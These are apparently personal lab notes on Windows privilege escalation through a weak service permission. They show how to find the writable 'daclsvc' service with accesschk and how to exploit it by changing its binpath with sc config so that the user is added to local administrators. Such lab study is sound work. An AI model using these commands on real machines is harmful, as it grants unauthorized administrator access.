### Detection

Windows VM

1. Command: C:\Users\User\Desktop\Tools\Accesschk\accesschk64.exe -wuvc Everyone
2. This command is checking which service has access to a group and the group here is Everyone.
3. ![[Pasted image 20250505005045.png]]
4. here we can see daclsvc has access to Everyone
5. this can be done via PowerUp as well
6. check for service permissions
7. Open command prompt and type: C:\Users\User\Desktop\Tools\Accesschk\accesschk64.exe -wuvc daclsvc
8. -c is to display the service name
9. Notice that the output suggests that the user “User-PC\User” has the “SERVICE_CHANGE_CONFIG” permission.
10. sc qc daclsvc

### Exploitation

Windows VM

1. In command prompt type: sc config daclsvc binpath= "net localgroup administrators user /add"
2. In command prompt type: sc start daclsvc
3. It is possible to confirm that the user was added to the local administrators group by typing the following in the command prompt: net localgroup administrators